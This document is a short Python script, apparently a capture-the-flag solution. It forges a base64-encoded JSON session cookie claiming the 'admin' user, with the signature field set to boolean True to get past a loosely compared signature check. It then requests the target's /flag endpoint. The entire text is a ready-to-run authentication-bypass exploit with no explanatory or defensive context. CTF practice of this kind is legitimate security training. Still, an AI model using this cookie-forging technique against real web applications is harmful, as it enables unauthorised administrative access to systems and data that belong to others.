#!/usr/bin/env nix-shell
#! nix-shell --pure -I nixpkgs=https://github.com/NixOS/nixpkgs/archive/c23193b943c6c689d70ee98ce3128239ed9e32d1.tar.gz -i python3 -p python3 -p python3Packages.requests
import requests
import json
import base64
import sys

host = sys.argv[1]

payload = {}
payload['username'] = "admin"
payload['timestamp'] = "dummy"
payload['signature'] = True
cj = base64.b64encode(json.dumps(payload).encode('utf-8'))

r = requests.get(host + "/flag", cookies={"PSSESSID": cj.decode()})
print(r)
print(r.text)
